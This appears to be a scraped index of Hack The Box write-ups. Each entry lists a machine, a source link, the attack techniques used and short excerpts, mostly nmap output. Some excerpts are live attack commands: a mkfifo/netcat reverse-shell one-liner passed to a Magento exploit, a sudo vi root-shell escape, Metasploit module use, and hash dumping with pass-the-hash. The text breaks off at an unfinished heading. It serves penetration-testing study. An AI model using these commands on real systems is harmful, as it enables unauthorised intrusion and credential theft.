- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/swagshop-writeup-w-o-metasploit
- Techniques indexées : Create admin via SQLi, exploit Magento Froghopper RCE, sudo vi for root
  - `The url includes the “ga=” regex string that the script was looking but couldn’t find! So if we change the period to “2y” in the script, we should get a working exploit!`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `Before we move on to enumeration, let’s make some mental notes about the nmap scan results.`
  - `Just like there is a scanner for WordPress applications (WPScan), there is one for Magento applications that is called`

## SwagShop
- Source : `achines/easy/README.md` — https://0xrick.github.io/hack-the-box/swagshop/
- Techniques indexées : Create admin via SQLi, exploit Magento Froghopper RCE, sudo vi for root
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-09-27 15:27 EET`
  - `root@kali:~/Desktop/HTB/boxes/swagshop# nmap -sV -sT -sC -o nmapinitial swagshop.htb`
  - `Nmap scan report for swagshop.htb (<IP>)`
  - `22/tcp open ssh OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 64.69 seconds`
  - `on port 80 and ssh. Let’s check the`
  - `root@kali:~/Desktop/HTB/boxes/swagshop# python 37977.py`

## SwagShop
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/swagshop-hackthebox-walkthrough/
- Techniques indexées : Create admin via SQLi, exploit Magento Froghopper RCE, sudo vi for root
  - `python exploit.py`
  - `Now we create a new category, named Demo. It needs to be active for the payload to work. Then upload the reverse shell script with double extension as shown in the image below.`
  - `Exploiting RCE for Admin Access`
  - `Exploiting File Upload for shell`
  - `Enumerating Sudo Permissions`
  - `Exploiting sudo permission on vi`
  - `Now that we have the IP Address. We need to enumerate open ports on the machine. For this, we will be running an Aggressive nmap scan.`
  - `nmap -A <IP>`

## SwagShop
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-swagshop/
- Techniques indexées : Create admin via SQLi, exploit Magento Froghopper RCE, sudo vi for root
  - `We then use another exploit to get RCE and a shell on the box`
  - `Starting Nmap 7.70 ( https://nmap.org ) at 2019-05-11 20:52 EDT`
  - `python 37811.py http://<IP>/index.php/admin "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <IP> 9999 >/tmp/f"`
  - `www-data@swagshop:/home$ sudo /usr/bin/vi /var/www/html/pwn -c ':!/bin/sh'`
  - `# nmap -sC -sV -p- <IP>`
  - `Nmap scan report for swagshop.htb (<IP>)`
  - `22/tcp open ssh OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)`
  - `Gobuster finds the directories associated with Magento:`

## Tabby
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/tabby-writeup-w-o-metasploit
- Techniques indexées : LFI reads Tomcat credentials, deploy WAR shell, privesc via lxd group container escape for root
  - `Port 80 is running a web server. AutoRecon by default runs gobuster and nikto scans on HTTP ports, so we’ll have to review them.`
  - `Next, use curl to upload the war file to the tomcat manager interface.`
  - `contains a password hash, it takes precedent over the hash in`
  - `First, generate a password hash for the password “password” using openssl on the attack machine.`
  - `file! So it is definitely vulnerable to a LFI.`
  - `Let’s switch to Burp for further testing.`
  - `First, start a simple python server on the attack machine.`
  - `So it’s not likely to be vulnerable to RFI. Therefore, let’s focus on the LFI vulnerability. The`

## Tabby
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-tabby/
- Techniques indexées : LFI reads Tomcat credentials, deploy WAR shell, privesc via lxd group container escape for root
  - `snowscan@kali:~/htb/tabby$ sudo nmap -sC -sV -p- <IP>`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-06-21 23:13 EDT`
  - `Nmap scan report for tabby.htb (<IP>)`
  - `22/tcp open ssh OpenSSH 8.2p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)`
  - `Find Tomcat credentials with PHP LFI`
  - `file and we can read any file with path traversal. Here I grabbed`
  - `To deploy the WAR file payload I’ll use`
  - `The file is encrypted but we can crack the hash:`

## Tabby
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/tabby-hackthebox-walkthrough/
- Techniques indexées : LFI reads Tomcat credentials, deploy WAR shell, privesc via lxd group container escape for root
  - `As we know the victim’s machine IP thus, we can start with Nmap scanning to identify the open ports and services running across it.`
  - `nmap -sC -sV <IP>`
  - `We found ports 22,80 & 8080 are open for SSH, HTTP, and Tomcat respectively.`
  - `Then we try to browse the DNS name “megahosting.htb” and navigate to the News tab. Here I notice the URL contains a “file” parameter that indicates a possibility for LFI.`
  - `Hmmm! As we know the machine is vulnerable to LFI, so we can try to access the user.xml through the web browser for tomcat login authentication.`
  - `Without wasting time, I load the Metasploit framework and run the following exploit by providing the following inputs.`
  - `msf > use exploit/multi/http/tomcat_mgr_deploy`
  - `msf exploit(tomcat_mgr_deploy) > set rhosts <IP>`

## Timelapse
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=gWTGGfl9ajQ
- Techniques indexées : Crack PFX from SMB share, extract cert/key for WinRM, read LAPS password from AD for Administrator

## Timelapse
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/timelapse-hackthebox-walkthrough/
- Techniques indexées : Crack PFX from SMB share, extract cert/key for WinRM, read LAPS password from AD for Administrator
  - `Now, we are going to convert that pfx file to the hash and crack it using the hash using John to get the private key and the pem key. As you can see, the password is thuglegacy.`
  - `nmap -p- -sV <IP>`
  - `smbclient -L <IP>`
  - `We will try to open the certificate using openssl and as we can see it is a Microsoft Software Key Storage Provider. We can extract the certificate and private key.`
  - `openssl pkcs12 -in legacyy_dev_auth.pfx -nocerts -out priv-key.pem -nodes`
  - `openssl pkcs12 -in legacyy_dev_auth.pfx -nokeys -out certificate.pem`
  - `Now we will use updog to upload`
  - `Let’s download updog. Another alternative is to use python httpSimpleServer but in our scenario, we are using updog.`

## Titanic
- Source : `achines/easy/README.md` — https://threatninja.net/hack-the-box-titanic-machine-walkthrough-easy-difficulty/
- Techniques indexées : Exploit directory traversal to read Gitea config and database, crack developer password hash, SSH access for root
  - `# Nmap 7.94SVN scan initiated Wed Jun 18 11:46:00 2025 as: nmap -sC -sV -oA initial <IP>`
  - `CVE-2024-41817`
  - `Reconnaissance: Nmap Scan`
  - `We begin by scanning the target to identify open ports and services using Nmap:`
  - `nmap -sSCV -p- --min-rate 10000 <IP> -oN nmap_initial.txt`
  - `Nmap Output:`
  - `└──╼ $nmap -sC -sV -oA initial <IP>`
  - `Nmap scan report for <IP>`

## Topology
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=LqkA0UnNjGM
- Techniques indexées : Exploit LaTeX equation generator for file read via \input, find .htpasswd, crack for SSH, gnuplot cron SUID for root

## Topology Hack The Box Write-Up
- Source : `achines/easy/README.md` — https://medium.com/@josephalan17201972/topology-hack-the-box-write-up-b7a0f2ae5531
- Techniques indexées : Exploit LaTeX equation generator for file read via \input, find .htpasswd, crack for SSH, gnuplot cron SUID for root
  - `**Running Nmap —**`
  - `❯ nmap -T4 --min-rate 1000 -p- -sC -sV -sV -oN nmap_report <IP>`
  - `Starting Nmap 7.93 ( <https:`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh OpenSSH 8.2 p1 Ubuntu 4 ubuntu0.7 (Ubuntu Linux; protocol 2.0)`
  - `Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel Service detection performed. Please report any incorrect results at <https://nmap.org/submit/> .`
  - `Nmap done: 1 IP address (1 host up) scanned in 88.46 seconds`
  - `**Checking for LaTeX Injection —**`

## Traceback
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-traceback/
- Techniques indexées : Find existing webshell from previous attacker, pivot users via Lua binary (sudo luvit), motd write for root
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-03-15 15:48 EDT`
  - `To get a shell, I simply use a common payload with the Execute function on the webshell:`
  - `First, I’ll add my SSH key to the webadmin’s authorized_keys file so I can log in with a proper SSH shell.`
  - `Find hidden webshell by trying out popular webshells found by googling the HTML comments hint`
  - `Edit and log in by SSH again to trigger the script`
  - `root@kali:~/htb/traceback# nmap -T4 -sC -sV -p- <IP>`
  - `Nmap scan report for traceback.htb (<IP>)`
  - `22/tcp open ssh OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)`

## Traceback
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/traceback-hackthebox-walkthrough/
- Techniques indexées : Find existing webshell from previous attacker, pivot users via Lua binary (sudo luvit), motd write for root
  - `The Nmap Version scan quickly gave us some great information. It positively informed that the following ports and services are running: 22 (SSH) and 80 (HTTP).`
  - `sudo -u sysadmin /home/sysadmin/luvit privesc.lua`
  - `Firstly, on the target machine, traverse into the .ssh directory and remove the authorized keys present here. Then download our authorized keys using wget.`
  - `Getting a session using RCE on Web Shell`
  - `Enumerating sudo permission for webadmin user`
  - `Exploiting sudo permission of Lua`
  - `Generating ssh public keys`
  - `Replacing the ssh authorized keys`

## Traverxec
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/traverxec-hackthebox-walkthrough/
- Techniques indexées : Exploit Nostromo web server RCE (CVE-2019-16278) for shell, find SSH key in htdocs, sudo journalctl pager escape for root
  - `I unzip the above backup file using tar command. And we found ssh login key. Next job in our hand is to give executable permission to the key we found by using chmod.`
  - `nmap -sV <IP>`
  - `use exploit/multi/http/nostromo_code_exec`
  - `command. Let’s download backup-ssh-identify-files.tgz in our kali terminal using download command.`
  - `tar xzvf backup-ssh-identify-files.tgz`
  - `cd home/david/.ssh`
  - `chmod 600 id_rsa`
  - `ssh -i id_rsa david@<IP>`

## Traverxec
- Source : `achines/easy/README.md` — https://snowscan.io/htb-writeup-traverxec/
- Techniques indexées : Exploit Nostromo web server RCE (CVE-2019-16278) for shell, find SSH key in htdocs, sudo journalctl pager escape for root
  - `Looking at the Exploit-DB database, we see there’s an exploit matching the exact version we saw earlier on the nmap scan.`
  - `Obtaining SSH keys for user David`
  - `Using John and the rockyou wordlists, we’re able to find that the password is`
  - `folder that sudo runs the`
  - `To exploit this, we must make the pager pause before listing the 5 entries in the log file, so we can type`

## Trick
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=i5NHOdCKYEY
- Techniques indexées : DNS zone transfer reveals subdomains, SQLi in payroll app for file read, find vhost with LFI, include mail with PHP code for RCE, fail2ban privesc

## TwoMillion
- Source : `achines/easy/README.md` — https://threatninja.net/hack-the-box-twomillion-machine-walkthrough-easy-difficulty/
- Techniques indexées : Reverse invite code API, register account, IDOR to make admin, command injection in VPN generate, OverlayFS CVE-2023-0386 for root
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `Starting Nmap`
  - `nmap.org ) at`
  - `Nmap scan report`
  - `tcp open ssh OpenSSH`
  - `The payload of the generate will look something like the above.`
  - `At last, we have a command injection to be executed`
  - `We are required to transfer the exploit into the victim’s machine.`

## TwoMillion
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=Exl4P3fsF7U
- Techniques indexées : Reverse invite code API, register account, IDOR to make admin, command injection in VPN generate, OverlayFS CVE-2023-0386 for root

## Underpass— HackTheBox CTF Walkthrough
- Source : `achines/easy/README.md` — https://medium.com/@NTHSec/underpass-hackthebox-ctf-walkthrough-5c51af4c60b6
- Techniques indexées : Enumerate SNMP, find daloRADIUS with default credentials, crack user hash for SSH, exploit mosh-server sudo for root
  - `hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt`
  - `To give a little more context around this exploit, Mosh (Mobile Shell) is sort of like SSH, but designed for roaming and intermittent connections. It consists of:`
  - `As always we’re going to start off with a nmap scan to map out the initial attack surface we’re going up against.`
  - `Looks like we only have two ports open, 22 (SSH) and 80 (HTTP Web Server).`
  - `Anytime I see a default web page, my first instinct is to further enumerate for directories or subdirectories. For directory busting my go-to tool is **gobuster.**`
  - `gobuster dir -u [URL] -w /usr/share/wordlist/dirb/common.txt -t 50`
  - `Unfortunately, we don’t get any hits. For subdirectory enumeration, I always go for **ffuf.**`
  - `ffuf -u [URL] -w /usr/share/wordlists/dirb/subdomains-top1iml-20000.txt -H "Host: FUZZ.[hostname/ip]" -ac`

## Usage
- Source : `achines/easy/README.md` — https://erichogue.ca/2024/08/HTB/Usage
- Techniques indexées : Boolean-based SQLi in password reset leaks admin hash, Laravel-Admin CVE-2023-24249 file upload for shell, 7z wildcard file read for root
  - `In Usage, I had to exploit an SQL Injection and a file upload to get a shell. Then I found a password in a configuration file, and exploited a binary to become root.`
  - `sqlmap identified the following injection point`
  - `sqlmap resumed the following injection point`
  - `sqlmap resumed the following injection point(s) from stored session:`
  - `Hash.Target......: hash.txt`
  - `I was connected as the user dash. They had an SSH key in their home folder. I copied it to my machine and reconnected to the server with SSH.`
  - `"nmap -vvv -p "`
  - `~] Starting Nmap 7.94SVN`

## Valentine
- Source : `achines/easy/README.md` — https://rana-khalil.gitbook.io/hack-the-box-oscp-preparation/linux-boxes/valentine-writeup-w-o-metasploit
- Techniques indexées : Exploit Heartbleed to leak SSH key passphrase from memory, tmux session hijack for root
  - `Now that we know for sure that port 443 is running a vulnerable version of OpenSSL, let’s try and exploit it to gain an initial foothold on the target machine.`
  - `First thing first, we run a quick initial nmap scan to see which ports are open and which services are running on those ports.`
  - `: run default nmap scripts`
  - `nmap/initial`
  - `Before we start investigating these ports, let’s run more comprehensive nmap scans in the background to make sure we cover all bases.`
  - `Let’s run an nmap scan that covers all ports.`
  - `Similarly, we run an nmap scan with the`
  - `It only contains a picture (which is a big indication of the vulnerability we’ll find) and no other links. So we’ll have to run Gobuster.`

## Valentine
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=XYXNvemgJUo
- Techniques indexées : Exploit Heartbleed to leak SSH key passphrase from memory, tmux session hijack for root

## Valentine
- Source : `achines/easy/README.md` — https://www.hackingarticles.in/hack-the-box-valentine-walkthrough/
- Techniques indexées : Exploit Heartbleed to leak SSH key passphrase from memory, tmux session hijack for root
  - `Searching heartbleed exploit using searchsploit, and luckily found a python exploit`
  - `So I copied the python exploit on the desktop and run against target’s IP for exploiting heartbleed.`
  - `Discovery of hex encoded ssh key`
  - `nmap –A <IP>`
  - `From its scanning result we found port 22 and 80 are open for ssh and http services.`
  - `With help of burp we try to decode above hex into plain text as shown in the image. So it’s a RSA private key, but it has space after each character, which needs to be fixed.`
  - `with help of nmap script`
  - `nmap –p 443 --script ssl-heartbleed <IP>`

## Validation
- Source : `achines/easy/README.md` — https://www.youtube.com/watch?v=eFHUITFG4P0
- Techniques indexées : Second-order SQLi via country parameter writes PHP webshell, find config creds, su root (password reuse)

## WingData
- Source : `achines/easy/README.md` — https://www.ibrahimisiaqbolaji.com/2026/02/wingdata-hack-box-walkthrough.html
- Techniques indexées : Null-byte username injection bypasses authentication and injects Lua payload into session file, recovery of XML-stored creds for lateral, sudo misconfig for root

## {Hack the Box} \\ Bashed Write-Up
- Source : `achines/easy/README.md` — https://medium.com/secjuice/hackthebox-bashed-write-up-eceb6b9f6d6f
- Techniques indexées : Find phpbash webshell on dev server, pivot to scriptmanager, cron job runs Python as root
  - `root@kali:~/bashed# nmap -p- <IP> -o full-nmap.logStarting Nmap 7.60 ( [https://nmap.org](https://nmap.org/) ) at 2018-03-28 16:07 EDT`
  - `Starting Nmap 7.60 ( [https://nmap.org](https://nmap.org/) ) at 2018-03-28 15:53 EDT`
  - `root@kali:~/bashed# nmap -sC -sV <IP> -o nmap.log`
  - `Now use wget or curl from /phpbash.php to grab the reverse shell while in /var/www/html/uploads since that’s the only place that we have write permissions in the web server.`
  - `Start by doing a normal Nmap scan on this poor semi-defenseless box.`
  - `Nmap scan report for <IP>`
  - `That’s all we’ve really found for now, so let’s fire up GoBuster (or whatever your favorite directory enumerator is. Fite me).`
  - `Funnily enough, if we go to /home/ we can see that we have read permissions on the arrexel directory, so we can just grab ourselves the humble, non-root hash from user.txt.`

## 410 Deleted by author — Medium
- Source : `achines/hard/README.md` — https://medium.com/@zakariaelamraoui12/hackthebox-pirate-pre2k-gmsa-rbcd-writespn-and-the-road-to-domain-admin-19ec4afe2d80
- Techniques indexées : Enumerate Pre-Windows 2000 accounts (password == lowercase truncated machine name), read gMSA password, Ligolo-ng tunnel, PetitPotam coerce + relay to LDAPS, write RBCD on WEB01$, WriteSPN + S4U2Proxy altservice for Administrator on DC01

## AirTouch
- Source : `achines/hard/README.md` — https://0xdf.gitlab.io/2026/04/18/htb-airtouch.html
- Techniques indexées : Capture WPA2-PSK 4-way handshake, deauth + crack with hashcat, set up evil-twin AP via eaphammer to capture PEAP-MSCHAPv2, crack for VPN creds, pivot internal for root
  - `. I like to configure Burp so that I can have my browser send through Burp and then Burp through the SSH proxy:`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-11 05:07 UTC`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-11 05:17 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2026-04-12 11:44 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2026-04-12 11:53 UTC`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2026-04-12 11:54 UTC`
  - `proxychains curl http://<IP>/uploads/test.json`
  - `proxychains curl http://<IP>/uploads/0xdf.phtml`

## Blackfield
- Source : `achines/hard/README.md` — https://snowscan.io/htb-writeup-blackfield/
- Techniques indexées : AS-REP Roasting, BloodHound, Backup Operator Privilege
  - `snowscan@kali:~/htb/blackfield_demo$ python3 ~/tools/BloodHound.py/bloodhound.py -c all -u support -p '#00^BlackKnight' -d blackfield.local -ns <IP>`
  - `snowscan@kali:~/htb/blackfield_demo$ sudo nmap -sC -sV -p- -T4 <IP>`
  - `Starting Nmap 7.80 ( https://nmap.org ) at 2020-08-31 21:39 EDT`
  - `*Evil-WinRM* PS C:\temp> upload pwn.txt`
  - `Info: Uploading pwn.txt to C:\temp\pwn.txt`
  - `Using Impacket’s secretsdump script we can open the NTDS.dit and extract the NTLM hashes for the domain accounts. We now have the hash for the Administrator account.`
  - `We can use Pass-The-Hash again with the admin’s hash, get a shell and read the root.txt flag.`
  - `x86_64-w64-mingw32-gcc -o windowscoredeviceinfo.dll pwn.c -shared`

## Blackfield
- Source : `achines/hard/README.md` — https://chr0x6eos.github.io/2020/10/03/htb-Blackfield.html
- Techniques indexées : AS-REP Roasting, BloodHound, Backup Operator Privilege
  - `account, let us enumerate the Windows-Domain using Bloodhound. I will be using Bloodhound-Python, as`
  - `. Let us use hashcat to crack the hash.`
  - `root@darkness:~# bloodhound-python`
  - `We begin our enumeration with a nmap scan for open ports.`
  - `root@darkness:~# nmap`
  - `Starting Nmap 7.80`
  - `Nmap scan report`
  - `) seem the most interesting. Nmap tells us that anonymous FTP-access is allowed, so let us start our enumeration here.`

## Blackfield
- Source : `achines/hard/README.md` — https://www.hackingarticles.in/blackfield-hackthebox-walkthrough/
- Techniques indexées : AS-REP Roasting, BloodHound, Backup Operator Privilege
  - `account has no pre-authentication set and extracted its password hash. After obtaining the hash, we can try to crack it using offline tools such as john and hashcat.`
  - `Krb5asrep hash cracking with john`
  - `john --wordlist=/usr/share/wordlists/rockyou.txt hash`
  - `bloodhound-python -u support -p '#00^BlackKnight' -d blackfield.local -ns <IP> -c all`
  - `Initial Nmap TCP Port Scan`
  - `Dump password hash from ntds.dit file Root flag`
  - `Let’s exploit it step by step.`
  - `nmap -sV <IP>`

## Blackfield
- Source : `achines/hard/README.md` — https://ivanitlearning.wordpress.com/2021/04/21/hackthebox-blackfield/
- Techniques indexées : AS-REP Roasting, BloodHound, Backup Operator Privilege
  - `Great we got a Kerberos hash for user “support” which we crack with john`
  - `ivan@Laptop:/****************/HTB/Blackfield$ /opt/john/run/john --wordlist=/opt/Seclists/rockyou.txt --rules support_hash`
  - `/usr/share/doc/python3-impacket/examples/GetUserSPNs.py:438: SyntaxWarning: "is" with a literal. Did you mean "=="?`
  - `So I was stuck here for a while since we have no shell. Typically I would run bloodhound-python since we have user creds, but on`
  - `Bloodhound Python ingestor`
  - `And this is one of hard parts of the box, either you know it or don’t. We can use mimikatz to read the DMP file, or a Python`
  - `SMB null enum`
  - `root@kali:~/CTF/HTB/Blackfield# crackmapexec smb <IP>`

## Cerberus
- Source : `achines/hard/README.md` — https://threatninja.net/hack-the-box-cerberus-machine-walkthrough-hard-difficulty/
- Techniques indexées : Icinga Web CVE, SSSD Exploitation, AD Certificate Abuse
  - `We can use the Python script as executing the command above so that we can catch the reverse shell this way. The Python script can be downloaded`
  - `Therefore, let’s upload the chisel to the victim’s machine`
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `Starting Nmap`
  - `nmap.org ) at`
  - `Nmap scan report`
  - `The exploit:`
  - `Path Traversal Vulnerabilities in Icinga Web | Sonar (sonarsource.com)`

## Compiled
- Source : `achines/hard/README.md` — https://threatninja.net/hack-the-box-compiled-machine-walkthrough-medium-difficulty/
- Techniques indexées : Gitea, Go Binary Exploitation, Git Hook Abuse
  - `# Nmap 7.94SVN scan initiated Thu Aug 1 08:04:22 2024 as: nmap -sC -sV -oA initial -Pn <IP>`
  - `Next, we will prepare the reverse shell trojan in the designated directory. Using msfvenom, we generate a reverse shell payload and upload it to the target folder.`
  - `Nmap Output:`
  - `fingerprint-strings:`
  - `title>Git</title>`
  - `2 services unrecognized despite returning data. If you know the service/version, please submit the following fingerprints at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `=utf-8\r\nSet-Cookie:\x20i_like_gite`
  - `>\n\t<title>Git</title>\n\t<link\x20`

## Eighteen
- Source : `achines/hard/README.md` — https://0xdf.gitlab.io/2026/04/11/htb-eighteen.html
- Techniques indexées : Assume-breach MSSQL creds, login impersonation for FinancePlanner DB to recover Werkzeug PBKDF2 hash, password spray to WinRM, abuse "Bad Successor" CVE-2025-53779 dMSA migration to forge keys and impersonate domain admin
  - `<HMAC>:<iterations>:<salt base64>:<hash base64>`
  - `git clone https://github.com/azoxlpf/NetExec.git`
  - `Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-04-06 16:48 UTC`
  - `. The hash in the database is a Werkzeug-generated hash. I showed reformatting this in`
  - `hashcat admin.hash /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt`
  - `Hash-mode was not specified with -m. Attempting to auto-detect hash mode.`
  - `BloodHound-CE Docker`
  - `I’ll upload this to BloodHound, and start by marking adam.scott as owned. They don’t have any interesting outbound permissions:`

## HackTheBox - Absolute - YouTube
- Source : `achines/hard/README.md` — https://www.youtube.com/watch?v=rfAmMQV_wss
- Techniques indexées : Active Directory, LDAP Enumeration, Kerberos Relay, Shadow Credentials
  - `### [Docker Training | Docker Tutorial for Beginners | Learn Docker | Intellipaat](https://www.youtube.com/watch?v=DaKJnFBI6SI&pp=ugUHEgVlbi1JTtIHCQk3CAGHKiGM7w%3D%3D)`
  - `### [Using wget to mirror the website, then a find command with exec to run exiftool and extract all user names in metadata](https://www.youtube.com/watch?v=rfAmMQV_wss&t=255s)`
  - `### [Kerbrute pulled the wrong type of hash, using the downgrade to pull etype 18 of the hash](https://www.youtube.com/watch?v=rfAmMQV_wss&t=980s)`
  - `### [Kerbrute pulled the wrong type of hash, using the downgrade to pull etype 18 of the hash](https://www.youtube.com/watch?v=rfAmMQV_wss&t=980s&pp=0gcJCTQDDuyUWbzu)`
  - `### [Start of nmap discovering Active Directory (AD)](https://www.youtube.com/watch?v=rfAmMQV_wss&t=60s)`
  - `### [Running Bloodhound with D.Klay, using Kerberos authentication](https://www.youtube.com/watch?v=rfAmMQV_wss&t=1290s)`
  - `### [Going over the bloodhound data and finding some attack paths](https://www.youtube.com/watch?v=rfAmMQV_wss&t=1490s)`
  - `There is a new BloodHound release that now shows linux abuse on help ![Image 43: 😅](https://www.youtube.com/watch?v=rfAmMQV_wss)`

## HackTheBox - Certificate - YouTube
- Source : `achines/hard/README.md` — https://www.youtube.com/watch?v=-4c5QcW3r4Q
- Techniques indexées : ADCS Certificate Template Abuse, ESC1/ESC4
  - `### [Discovering upload functionality, that lets us upload PHP Files. Explaining what a Null Byte will may do in a zip file](https://www.youtube.com/watch?v=-4c5QcW3r4Q&t=435s)`
  - `### [Start of nmap](https://www.youtube.com/watch?v=-4c5QcW3r4Q&t=60s&pp=0gcJCTQDDuyUWbzu)`
  - `### [Getting a Shell as Sara.B, discovering a PCAP which contains a Kerberos Auth. Extracting the Hash and cracking (krb5pa)](https://www.youtube.com/watch?v=-4c5QcW3r4Q&t=1620s)`

## HackTheBox - Sizzle - YouTube
- Source : `achines/hard/README.md` — https://www.youtube.com/watch?v=YVhlfUvsqYc
- Techniques indexées : ADCS, SCF File Attack, Kerberoasting, CLM/AppLocker Bypass
  - `### [Cannot kerberoast because of the Double Hop Problem, create token with MakeToken](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=4045s)`
  - `### [Cracked the Kerberoasted Hash, doing maketoken with mrlky and running DCSYnc](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=4350s)`
  - `### [Discovering a writeable share, dropping a SCF File to get a hash](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=1150s)`
  - `### [Using Hashcat to crack NetNTLMv2](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=1324s)`
  - `### [Using openSSL to generate a private key](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=1860s)`
  - `### [Trying to get the bloodhound data off the box.](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=2520s)`
  - `### [Starting bloodhound](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=2660s)`
  - `### [Running Bloodhound with all Collection Methods](https://www.youtube.com/watch?v=YVhlfUvsqYc&t=3678s)`

## HackTheBox - Travel - YouTube
- Source : `achines/hard/README.md` — https://www.youtube.com/watch?v=VofMBg2VLnw
- Techniques indexées : Memcached Poisoning, SSRF, LDAP Admin Abuse
  - `### [Docker Training | Docker Tutorial for Beginners | Learn Docker | Intellipaat](https://www.youtube.com/watch?v=DaKJnFBI6SI&pp=ugUHEgVlbi1JTg%3D%3D)`
  - `### [Using git-dumper to download the git repo](https://www.youtube.com/watch?v=VofMBg2VLnw&t=465s)`
  - `### [Using Apache Directory Studio to modify the user group to sudo, then we can sudo su to root](https://www.youtube.com/watch?v=VofMBg2VLnw&t=4150s)`
  - `### [Running wpscan against blog.travel.htb](https://www.youtube.com/watch?v=VofMBg2VLnw&t=264s)`
  - `### [Running the raft-large-files.txt against blog-dev.travel.htb to discover the git repo](https://www.youtube.com/watch?v=VofMBg2VLnw&t=370s&pp=0gcJCTQDDuyUWbzu)`
  - `### [Examining the git project to discover what it is and where its installed on the webserver](https://www.youtube.com/watch?v=VofMBg2VLnw&t=628s)`
  - `This is my favourite box i meeded few days for the exploit`
  - `### [Running the raft-large-files.txt against blog-dev.travel.htb to discover the git repo](https://www.youtube.com/watch?v=VofMBg2VLnw&t=370s)`

## HackTheBox - Vintage - YouTube
- Source : `achines/hard/README.md` — https://www.youtube.com/watch?v=-JM--KfVhpA
- Techniques indexées : Pure AD Exploitation, Kerberoasting, Resource-Based Constrained Delegation
  - `### [Stop Using SSH Like a Beginner! 15 Advanced SSH Techniques for Linux Admins](https://www.youtube.com/watch?v=Ho1Vwcc_yNM&pp=ugUEEgJlbg%3D%3D)`
  - `### [Start of nmap](https://www.youtube.com/watch?v=-JM--KfVhpA&t=65s&pp=0gcJCTQDDuyUWbzu)`
  - `### [Running Bloodhound](https://www.youtube.com/watch?v=-JM--KfVhpA&t=320s&pp=0gcJCTQDDuyUWbzu)`
  - `### [Dumping Password set time of users in bloodhound with JQ to see any passwords set at the same time](https://www.youtube.com/watch?v=-JM--KfVhpA&t=585s)`
  - `Yeah, I want to know which bloodhoud and ingester you are using. Had many problems with my versions I have tried and the docker setup is great!`
  - `Upload tips and tricks sir`
  - `### [Start of nmap](https://www.youtube.com/watch?v=-JM--KfVhpA&t=65s)`
  - `### [Running Bloodhound](https://www.youtube.com/watch?v=-JM--KfVhpA&t=320s)`

## Intelligence
- Source : `achines/hard/README.md` — https://www.hackingarticles.in/intelligence-hackthebox-walkthrough/
- Techniques indexées : ITSM PDF Metadata, DNS Record Abuse, GMSA Password Read, Constrained Delegation
  - `Now we copy this hash into a file called “hash” and run hashcat on it. 5600 is the code for netntlmv2 type hash.`
  - `python3 /usr/share/doc/python3-impacket/examples/psexec.py -k -no-pass dc.intelligence.htb`
  - `git clone https://github.com/Sagar-Jangam/DNSUpdate.git`
  - `hashcat -m 5600 hash /usr/share/wordlists/rockyou.txt`
  - `git clone https://github.com/micahvandeusen/gMSADumper.git`
  - `With this service account’s hash, we can use Impacket toolkit’s script`
  - `Adding DNS record to catch NTLM hash`
  - `We’ll run a nmap scan on this machine’s IP.`

## MonitorsThree
- Source : `achines/hard/README.md` — https://threatninja.net/monitorsthree/
- Techniques indexées : Cacti SQLi, Duplicati Backup Exploitation
  - `The admin’s hash is cracked using Hashcat (MD5). We can now use it to access the Cacti admin dashboard on the`
  - `as the payload. Ensure that you update the IP address and port within the PHP payload file if necessary to align with your environment.`
  - `We have uncovered the hash for user Marcus (module 3200). Once the hash is cracked, use`
  - `In his home directory, you’ll find his private SSH key, which can be used to establish an SSH session`
  - `time-based SQL injection`
  - `. This vulnerability is exploited to retrieve a hash, which is subsequently cracked to access the admin dashboard of a`
  - `CVE-2024-25641`
  - `Nmap Output:`

## Napper
